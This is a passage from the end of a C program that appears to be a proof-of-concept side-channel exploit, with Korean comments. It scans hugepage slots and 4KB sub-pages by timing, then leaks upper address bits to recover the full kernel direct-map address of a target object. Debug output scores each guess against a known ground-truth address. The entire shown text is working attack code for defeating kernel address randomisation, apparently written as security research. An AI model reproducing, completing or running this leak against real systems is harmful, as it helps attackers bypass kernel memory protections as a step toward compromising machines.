    int candidate_slots[MAX_CANDIDATES];

    phase1_scan(q0, q1, qC, 0, d0, d1);
    int num_candidates = find_candidates(d0, d1, candidate_slots);

    if (num_candidates == 0) {
        int n_skip = phase1_scan(q0, q1, qC, 1, d0, d1);
        if (n_skip && VB)
            fprintf(stderr, "leak: phase1(2MB) skipped %d/%d slots (hugepage map fail)\n",
                    n_skip, NUM_2MB_SLOTS);
        num_candidates = find_candidates(d0, d1, candidate_slots);
    }

    // ── LEAK phase2: 후보 슬롯마다 4KB sub-page argmin ──
    int candidate_subpages[MAX_CANDIDATES];
    double *prof = malloc(NUM_SUBPAGES * sizeof(*prof));
    unsigned gt_slot_d = (unsigned)((msg0_addr >> 21) & 0x7FF);
    unsigned gt_sub_d  = (unsigned)((msg0_addr >> 12) & 0x1FF);

    for (int c = 0; c < num_candidates; c++) {
        int sub = locate_subpage(candidate_slots[c], q0, qC, prof);
        if (sub < 0) {
            cleanup_queues();
            return 1;
        }
        candidate_subpages[c] = sub;
        // 진단(VERBOSE): GT 슬롯이면 sub-page 판정 기준 비교 (|dev| max vs argmin vs argmax)
        if (VB && candidate_slots[c] == (int)gt_slot_d) {
            double srt[NUM_SUBPAGES]; memcpy(srt, prof, sizeof(srt));
            qsort(srt, NUM_SUBPAGES, sizeof(double), cmp_double);
            double med = srt[NUM_SUBPAGES / 2], dgt = prof[gt_sub_d];
            double devgt = dgt - med < 0 ? med - dgt : dgt - med;
            int rmin = 0, rmax = 0, rdev = 0;   // 0 = 최상 (타겟이 그 기준 1등)
            for (unsigned s = 0; s < NUM_SUBPAGES; s++) {
                if (prof[s] < dgt) rmin++;
                if (prof[s] > dgt) rmax++;
                double dv = prof[s] - med < 0 ? med - prof[s] : prof[s] - med;
                if (dv > devgt) rdev++;
            }
            fprintf(stderr, "phase2-dbg gt_sub=0x%03x d=%.1f med=%.1f | rank_min=%d rank_max=%d rank_dev=%d /512 | chosen=0x%03x %s\n",
                    gt_sub_d, dgt, med, rmin, rmax, rdev, sub, sub == (int)gt_sub_d ? "OK" : "MISS");
        }
    }
    free(prof);

    report_results(num_candidates, candidate_slots, candidate_subpages,
                   d0, d1, dpm_base, msg0_addr, control_addr, msg0_pagesize);

    // ── 상위비트(band) leak → 완전 주소 복원 ──
    if (num_candidates >= 1) {
        unsigned long lo = ((unsigned long)candidate_slots[0] << 21)
                         | ((unsigned long)candidate_subpages[0] << 12);   // way-pred VA[31:12]
        int band = leak_band(q0, lo);
        if (band >= 0) {
            unsigned long full   = DMAP_BASE + (unsigned long)band * BAND_GB4 + lo;
            unsigned long gt_full = msg0_addr & ~0xFFFUL;
            printf("=> FULL-ADDR leak: band=%d  full_page=0x%012lx  (GT=0x%012lx)  %s\n",
                   band, full, gt_full, full == gt_full ? "✓ 완전복원" : "✗");
        }
    }

    cleanup_queues();
    return 0;
}
